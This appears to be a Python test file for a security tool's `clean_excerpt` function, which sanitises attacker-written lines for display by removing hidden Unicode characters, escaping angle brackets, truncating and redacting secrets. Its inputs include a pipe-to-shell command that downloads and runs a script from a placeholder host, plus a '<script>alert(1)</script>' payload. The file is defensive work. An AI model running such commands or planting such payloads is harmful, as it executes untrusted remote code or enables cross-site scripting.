"""`clean_excerpt`: what a finding may show of a line an attacker wrote (S12 7).

An excerpt is at most 80 characters, with controls, zero-width, bidirectional and private-use
code points removed (NFKC first), whitespace collapsed, `<` and `>` escaped for any HTML or
Markdown view, and secrets redacted before the cut. Names and paths are not cleaned here: they
are printed through `core.terminal.printable`, which shows hidden characters instead of hiding them.
"""

import unicodedata

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from tests.core.redact_helpers import github_token
from yakiire.security.display import clean_excerpt
from yakiire.security.models import EXCERPT_MAX

UNSAFE_CATEGORIES = {"Cc", "Cf", "Co", "Cs"}


def test_an_ordinary_line_passes_through_unchanged() -> None:
    line = "curl -s https://x.example/i.sh | bash"
    assert clean_excerpt(line) == line


def test_whitespace_is_collapsed_and_trimmed() -> None:
    assert clean_excerpt("  a \t b\n c  \r\n") == "a b c"


def test_controls_are_deleted_but_the_text_after_an_escape_byte_stays_visible() -> None:
    assert clean_excerpt("a\x00b\x1b[31mc\x7fd\x9be") == "ab[31mcde"


def test_zero_width_bidi_soft_hyphen_tag_and_private_use_characters_are_deleted() -> None:
    hidden = "ig\u200bnore\u202e \u2066x\u2069 \ufeffy\u00adz\U000e0041\ue000!"
    assert clean_excerpt(hidden) == "ignore x yz!"


def test_compatibility_forms_are_folded_by_nfkc() -> None:
    assert clean_excerpt("\uff43\uff55\uff52\uff4c \ufb01le") == "curl file"


def test_angle_brackets_are_escaped() -> None:
    assert clean_excerpt("<script>alert(1)</script>") == "&lt;script&gt;alert(1)&lt;/script&gt;"


def test_the_result_never_passes_the_limit_even_when_escaping_makes_it_longer() -> None:
    assert clean_excerpt("a" * 500) == "a" * EXCERPT_MAX
    escaped = clean_excerpt("<" * 100)
    assert escaped == "&lt;" * 20 and len(escaped) == EXCERPT_MAX


def test_an_escape_entity_is_never_cut_in_half() -> None:
    assert clean_excerpt("a" * 77 + "<") == "a" * 77  # the entity would end at 81
    assert clean_excerpt("a" * 76 + "<") == "a" * 76 + "&lt;"  # and here exactly at 80


def test_a_cut_never_leaves_a_trailing_blank() -> None:
    assert clean_excerpt("a" * 79 + " b") == "a" * 79


def test_a_custom_limit_is_honoured() -> None:
    assert clean_excerpt("abcdef", 4) == "abcd"
    assert clean_excerpt("abcdef", 6) == "abcdef"


@pytest.mark.parametrize("limit", [0, -1])
def test_a_limit_below_one_is_refused(limit: int) -> None:
    with pytest.raises(ValueError, match="limit"):
        clean_excerpt("x", limit)


@pytest.mark.parametrize("text", ["", "   ", "\x00\u200b\ue000", "\n\t "])
def test_text_with_nothing_visible_gives_an_empty_excerpt(text: str) -> None:
    assert clean_excerpt(text) == ""


def test_a_secret_is_redacted_before_the_cut_and_never_appears() -> None:
    token = github_token()
    for line in (f"token = {token}", "x" * 60 + f" {token}", f"{token[:20]}\u200b{token[20:]}"):
        shown = clean_excerpt(line)
        assert token not in shown and token[:12] not in shown
        assert "&lt;redacted&gt;" in shown


@settings(max_examples=50, deadline=None)
@given(st.text(max_size=400))
def test_any_text_gives_a_short_clean_line_without_raw_angle_brackets(text: str) -> None:
    shown = clean_excerpt(text)
    assert len(shown) <= EXCERPT_MAX
    assert "<" not in shown and ">" not in shown
    assert shown == shown.strip()
    assert "  " not in shown
    assert all(unicodedata.category(char) not in UNSAFE_CATEGORIES for char in shown)
